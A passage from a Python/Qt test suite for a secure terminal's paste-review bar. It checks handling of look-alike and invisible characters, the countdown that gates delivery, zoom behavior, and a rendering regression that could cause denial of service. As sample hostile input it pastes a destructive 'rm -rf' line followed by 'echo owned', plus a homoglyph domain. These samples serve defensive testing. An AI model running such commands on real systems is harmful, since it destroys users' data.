           'tier %r keeps the visible look-alike (the amber printable-unicode tier)' % _mode)

# --- ai-review #1: inserting combining marks into an ALREADY-CAPPED run must not desync
# the caret -- start+len(chunk) over-counts when the cap silently drops the excess marks,
# so a later Backspace would edit the wrong character of the pending command.
from secure_terminal.sanitize import _COMBINING_RUN_MAX as _CRM                  # noqa: E402
_ced = _bar._editor
_mark = '\u0301'                     # COMBINING ACUTE ACCENT (U+0301)
_cbase = 'a' + (_mark * _CRM)              # a base char + a FULL cap of combining marks
_ced.set_source(_cbase + 'bcdef')
_ced._pos = len(_cbase)                    # caret right after the capped run, before 'bcdef'
_cbefore = _ced.source()
_ced._insert(_mark * 3)                    # 3 more marks -> all dropped by the run cap
ok(_ced.source() == _cbefore,
   'ai-review#1: inserting into a capped run drops the excess (stored text unchanged)')
ok(_ced._pos == len(_cbase),
   'ai-review#1: the caret stays put after a fully-dropped insert (no skip into bcdef)')

# --- STATE-AWARE transforms + per-criterion VERDICT ---------------------------
# The three transform buttons reflect what they would do to the CURRENT box: a no-op
# transform (its result already == the box) is CHECKED + disabled; an active one keeps
# its result-safety tint. The "Outcome if delivered now" verdict names the same three
# criteria (a checked button == a satisfied row). _CHK/_CROSS from the review module.
_CHK, _CROSS = _rev._SAFE_GLYPH, _rev._CROSS_GLYPH
CJK = chr(0x4E2D)        # a CJK ideograph: honest non-ASCII, no ASCII fold, not a look-alike

# (a) pure-ASCII paste (the multi-line forced-review case): ALL three transforms no-op
_sa = _FakeTerm()
_bar.show_review(_sa, 'echo hi\necho bye\n', 0, 'paste')
ok(not _bar._strip.isEnabled() and not _bar._fold.isEnabled() and not _bar._keep.isEnabled(),
   'pure ASCII: all three transforms are no-ops -> disabled')
ok(_CHK in _bar._strip.text() and _CHK in _bar._fold.text() and _CHK in _bar._keep.text(),
   'a no-op transform is checked')
ok('already plain ASCII' in _bar._transform_header.text(),
   'the header notes there is nothing to transform when the box is pure ASCII')
ok('no change' in _bar._strip_cap.text(), 'a no-op transform caption reads "no change"')
_dsa = _bar._detail.text()
ok('Outcome if delivered now' in _dsa, 'the verdict block renders')
ok(_CROSS not in _dsa, 'pure ASCII: every verdict criterion is met (no cross)')
ok(_bar._deliver.isEnabled() and _bar._deliver.text() == 'Paste ASCII',
   'a pure-ASCII paste delivers as ASCII')
_bar._choose('reject')

# (b) look-alike, NO invisibles: Keep is a no-op; Strip + Fold are active
_sb = _FakeTerm()
_bar.show_review(_sb, 'ex' + CYR_A + 'mple.com', 0, 'paste')
ok(not _bar._keep.isEnabled() and _CHK in _bar._keep.text(),
   'no invisibles: Keep printable is a no-op (checked + disabled)')
ok(_bar._strip.isEnabled() and _bar._fold.isEnabled()
   and _rev.SAFE_FG in _bar._strip.styleSheet(),
   'Strip + ASCII-fold stay active (green) while a look-alike remains')
ok('already plain ASCII' not in _bar._transform_header.text(),
   'the header is NOT the all-ASCII note while a look-alike remains')
_dsb = _bar._detail.text()
ok('Look-alikes folded / none' in _dsb and 'Plain ASCII' in _dsb,
   'the verdict names the ASCII + look-alike criteria')
ok(_CROSS in _dsb and _rev.CAUTION_FG in _dsb,
   'an unmet ASCII/look-alike criterion is an amber cross (a choice, not danger)')
_bar._choose('reject')

# (c) honest non-ASCII, NO look-alike: Strip == Fold, so Fold says "same as Strip"
_sc = _FakeTerm()
_bar.show_review(_sc, 'ab' + CJK, 0, 'paste')
ok(_bar._strip.isEnabled() and _bar._fold.isEnabled(),
   'honest non-ASCII: Strip + Fold both change the box')
ok('same as Strip' in _bar._fold_cap.text(),
   'with no look-alike ASCII-fold equals Strip -- the caption says so')
_bar._choose('reject')

# (d) verdict GATE: while an invisible/bidi/control remains, the invisibles-removed row is
# an UNMET RED cross (the hard Deliver gate), distinct from the amber choice-crosses
_sd = _FakeTerm()
_bar.show_review(_sd, _raw, 0, 'paste')            # revealed: RTL + ZWSP present
_dsd = _bar._detail.text()
ok('Invisible / reordering removed' in _dsd, 'the verdict names the invisibles gate')
ok(_rev.RISK_FG in _dsd,
   'the invisibles-removed criterion is a RED cross while hidden chars remain (the gate)')
_bar._choose('reject')

# CANARY: the state-aware Strip button + verdict depend on the REAL sanitize_clipboard --
# stub it to identity and Strip wrongly reads as a no-op on non-ASCII (teeth).
_saved_sc = _rev.sanitize_clipboard
_rev.sanitize_clipboard = lambda t: t
try:
    _cbsa = ReviewBar(QWidget())
    _cbsa.show_review(_FakeTerm(), 'ex' + CYR_A + 'mple', 0, 'paste')
    ok(not _cbsa._strip.isEnabled(),
       'CANARY: state-aware Strip depends on real sanitize_clipboard (has teeth)')
finally:
    _rev.sanitize_clipboard = _saved_sc

# --- ai-review codex#1: a paste INTO the box re-arms the countdown --------------
# The smarter countdown must still re-arm on a BULK paste (a fresh payload cannot skip
# the anti-fat-finger delay by landing after an earlier countdown elapsed), even though
# an ordinary keystroke does not re-arm.
_tp = _FakeTerm()
_bar.show_review(_tp, 'safe\ntext\n', 3, 'paste')
_bar._do_strip()
_bar._tick(); _bar._tick(); _bar._tick()
ok(_bar._deliver.isEnabled(), 'precondition: countdown elapsed, Deliver enabled')
QGuiApplication.clipboard().setText('rm -rf /tmp/x\necho owned')
_bar._editor._paste_clipboard()                    # Ctrl+V a fresh multi-line payload
ok(not _bar._deliver.isEnabled() and _bar._remaining > 0,
   'codex#1: a paste into the box re-arms the countdown (payload cannot skip the delay)')
_bar._tick(); _bar._tick(); _bar._tick()
ok(_bar._deliver.isEnabled(), 'countdown elapses again')
_bar._editor.keyPressEvent(key_ev(Qt.Key.Key_Z, text='z'))   # a plain keystroke
ok(_bar._deliver.isEnabled() and _bar._remaining == 0,
   'codex#1: a plain keystroke does NOT re-arm (only a paste/transform does)')
_bar._choose('reject')

# --- ai-review codex#2: transform state + verdict judge the UN-SHOWN TAIL -------
# A look-alike PAST the box cap must keep Strip/Fold active and the verdict honest --
# state judged on the shown box alone falsely disabled them and claimed plain ASCII.
_tt2 = _FakeTerm()
_bar.show_review(_tt2, 'A' * _rev._BOX_MAX + CYR_A, 0, 'paste')
ok(_bar._strip.isEnabled() and _bar._fold.isEnabled(),
   'codex#2: a tail look-alike keeps Strip + Fold active (not falsely no-op)')
ok('already plain ASCII' not in _bar._transform_header.text(),
   'codex#2: the header does not claim plain ASCII while the tail has a look-alike')
ok('look-alikes remain' in _bar._detail.text(),
   'codex#2: the verdict reports look-alikes remain (tail not certified clean)')
_bar._do_strip()                                   # strip neutralizes box + tail
ok('look-alikes remain' not in _bar._detail.text(),
   'codex#2: after Strip the tail is folded/stripped -> verdict clears the look-alike row')
_bar._choose('reject')

# --- ai-review codex#3: "folded / none" uses the confusable count, not fold-no-op ---
# Honest non-ASCII with NO look-alike (CJK) must read the look-alike row as MET; fold is
# not a no-op there (it drops the CJK), so keying it to fold-no-op was a false "remain".
_tt3 = _FakeTerm()
_bar.show_review(_tt3, 'ab' + CJK, 0, 'paste')
ok('Look-alikes folded / none' in _bar._detail.text(), 'the verdict names the look-alike row')
ok('look-alikes remain' not in _bar._detail.text(),
   'codex#3: no look-alike -> "folded / none" is MET (a CJK char is not a look-alike)')
ok('unicode kept' in _bar._detail.text(),
   'codex#3: the CJK still marks Plain ASCII unmet (honest non-ASCII)')
_bar._choose('reject')

# --- FULL-BAR ZOOM: every text widget scales, not just the editor box ----------
_zt = _FakeTerm()
_bar.show_review(_zt, _raw, 0, 'paste')
_bar.apply_zoom(100)
_base100 = _bar._summary.font().pointSize()
_cap100 = _bar._strip_cap.font().pointSize()
_bar.apply_zoom(200)
ok(_bar._summary.font().pointSize() > _base100
   and _bar._detail.font().pointSize() > _base100
   and _bar._deliver.font().pointSize() > _base100
   and _bar._strip.font().pointSize() > _base100,
   'apply_zoom scales the summary, detail table and buttons (not just the box)')
ok(_bar._strip_cap.font().pointSize() > _cap100,
   'apply_zoom scales the transform captions too')
ok(_bar._strip_cap.font().pointSize() < _bar._summary.font().pointSize(),
   'captions scale a touch smaller than the primary text')

# responsive transform row: a narrow bar hides the captions AND shortens the button
# labels (tooltip keeps the gloss + full name), so the row fits instead of clipping.
_bar.apply_zoom(100)                               # threshold = 560 px at 100%
_bar.resize(400, 300)
_bar.resizeEvent(QResizeEvent(_bar.size(), QSize(900, 300)))
ok(not _bar._strip_cap.isVisibleTo(_bar),
   'responsive: a narrow bar hides the transform captions')
ok(_bar._strip.text() == 'Strip' and _bar._keep.text() == 'Keep unicode'
   and _bar._restore.text() == 'Restore',
   'responsive: a narrow bar uses the SHORT button labels (no clipping): %r'
   % ((_bar._strip.text(), _bar._keep.text(), _bar._restore.text()),))
_bar.resize(900, 300)
_bar.resizeEvent(QResizeEvent(_bar.size(), QSize(400, 300)))
ok(_bar._strip_cap.isVisibleTo(_bar),
   'responsive: a wide bar shows the transform captions')
ok(_bar._strip.text() == 'Strip unicode' and _bar._keep.text() == 'Keep printable unicode'
   and _bar._restore.text() == 'Restore original',
   'responsive: a wide bar restores the full button labels')
# codex#4: ZOOM alone (no resize) must recompute narrow-mode. At 900px width, zoom 200
# scales the threshold to 1120 > 900, so it flips to narrow + short labels with NO resize.
_bar.apply_zoom(200)
ok(_bar._narrow and _bar._strip.text() == 'Strip'
   and not _bar._strip_cap.isVisibleTo(_bar),
   'codex#4: zooming past the breakpoint switches to narrow (short labels) without a resize')
_bar.apply_zoom(100)
ok((not _bar._narrow) and _bar._strip.text() == 'Strip unicode',
   'codex#4: zooming back out restores wide mode + full labels')
# a resize while NO review is open (bar between reviews) is a safe no-op relabel
_bar._choose('reject')
_bar.resize(420, 300)
_bar.resizeEvent(QResizeEvent(_bar.size(), QSize(900, 300)))
ok(_bar._restore.text() == 'Restore' and _bar.reviewed_term() is None,
   'responsive: a resize with no review open relabels Restore without touching transforms')
# the construction guard: a resize BEFORE the widget groups are wired (empty caps) is a
# safe no-op -- offscreen never fires it on its own, so force it. Restore is left untouched.
_bar._restore.setText('SENTINEL')
_saved_caps = _bar._zoom_caps
_bar._zoom_caps = ()
_bar.resizeEvent(QResizeEvent(_bar.size(), _bar.size()))
ok(_bar._restore.text() == 'SENTINEL',
   'resizeEvent with empty widget groups skips the relabel (the construction guard)')
_bar._zoom_caps = _saved_caps

# Ctrl+wheel over the bar (not only the box) zooms the tab; a plain wheel does not
_zoom_calls = []
_win._on_zoom_step = lambda d: _zoom_calls.append(d)
_win.zoom_reset = lambda: _zoom_calls.append('reset')
_wev_ctrl = QWheelEvent(QPointF(1, 1), QPointF(1, 1), QPoint(0, 0), QPoint(0, 120),
                        Qt.MouseButton.NoButton, Qt.KeyboardModifier.ControlModifier,
                        Qt.ScrollPhase.NoScrollPhase, False)
_bar.wheelEvent(_wev_ctrl)
eq(_zoom_calls, [1], 'Ctrl+wheel over the bar zooms the tab in')
_wev_plain = QWheelEvent(QPointF(1, 1), QPointF(1, 1), QPoint(0, 0), QPoint(0, 120),
                         Qt.MouseButton.NoButton, Qt.KeyboardModifier.NoModifier,
                         Qt.ScrollPhase.NoScrollPhase, False)
_bar.wheelEvent(_wev_plain)
eq(_zoom_calls, [1], 'a plain wheel over the bar does not zoom')
_bar._choose('reject')

# the Reject BUTTON itself (its clicked lambda) backs out, same as Esc / _choose
_trj = _FakeTerm()
_bar.show_review(_trj, _raw, 0, 'paste')
_bar._reject.click()
eq(_trj.dispatched, [('paste', 'reject')], 'the Reject button dispatches a reject')

# --- KEYBOARD ZOOM in the box: Ctrl +/=/-/0 drive the window zoom, not swallowed --
_zoom_calls.clear()
_ed = _bar._editor
_ed.set_source('')
_ed.keyPressEvent(key_ev(Qt.Key.Key_Equal, Qt.KeyboardModifier.ControlModifier, '='))
_ed.keyPressEvent(key_ev(Qt.Key.Key_Plus, Qt.KeyboardModifier.ControlModifier, '+'))
_ed.keyPressEvent(key_ev(Qt.Key.Key_Minus, Qt.KeyboardModifier.ControlModifier, '-'))
_ed.keyPressEvent(key_ev(Qt.Key.Key_0, Qt.KeyboardModifier.ControlModifier, '0'))
eq(_zoom_calls, [1, 1, -1, 'reset'],
   'Ctrl +/=/-/0 in the box drive the window zoom instead of being swallowed')
ok('=' not in _ed.source() and '+' not in _ed.source()
   and '-' not in _ed.source() and '0' not in _ed.source(),
   'the zoom chords (incl. Ctrl+-) never reach the box as typed characters')
# a box whose top-level window has no zoom hooks: Ctrl-zoom is a safe no-op.
# Keep a reference to the bare parent so its C++ object is not GC'd out from under the box.
_bare_win = QWidget()
_ne = RevealedEditor(_bare_win)
_ne.keyPressEvent(key_ev(Qt.Key.Key_Plus, Qt.KeyboardModifier.ControlModifier, '+'))
_ne.keyPressEvent(key_ev(Qt.Key.Key_0, Qt.KeyboardModifier.ControlModifier, '0'))
ok(_ne.source() == '', 'Ctrl-zoom with no zoomable window is a safe no-op (nothing typed)')

# NOTE: the "decision row overlaps the Outcome table" regression is gated shot-side, in
# secure-terminal-shots-tests/shot_generators_smoke_test.sh (review_shot_overlap_check.py):
# the overlap only manifests under the shot's host+show+adjustSize sizing, which a bare
# ReviewBar.adjustSize() here does NOT reproduce (so a bar-only geometry assertion would
# pass on the buggy tree too -- no teeth).

# --- REGRESSION: the revealed box renders in LINEAR time (no per-run relayout DoS) ---
# A revealed paste whose chars alternate marking classes expands into one render run
# PER character; RevealedEditor._render rebuilds the whole document, so inserting each
# run OUTSIDE a QTextCursor edit block re-laid-out the growing block on every call --
# O(n^2). A few-thousand-char review paste then froze the box for tens of seconds to
# minutes (a DoS on the one surface that handles untrusted text). The fix wraps the
# rebuild in beginEditBlock/endEditBlock (one relayout). Bound generously: the fixed
# path renders this in well under a second; the quadratic path needs tens of seconds.
_tdos = _FakeTerm()
_dos_payload = (CYR_A + 'a') * 2000        # 4000 chars, a new marking run per char
_t0 = time.monotonic()
_bar.show_review(_tdos, _dos_payload, 0, 'paste')
_dos_dt = time.monotonic() - _t0
ok(_bar._editor.document().characterCount() > 4000,
   'the revealed box rendered the large payload (not truncated): %d chars'
   % _bar._editor.document().characterCount())
ok(_dos_dt < 10.0,
   'revealed-box render of a 4000-char alternating payload is linear-fast '
   '(%.2fs; the pre-fix per-run relayout was quadratic -- tens of seconds)' % _dos_dt)
_bar.hide_review()

APP.processEvents()
print('secure-terminal-tests(review): all passed' if not _failures else
      'secure-terminal-tests(review): %d failed' % _failures)
sys.exit(1 if _failures else 0)
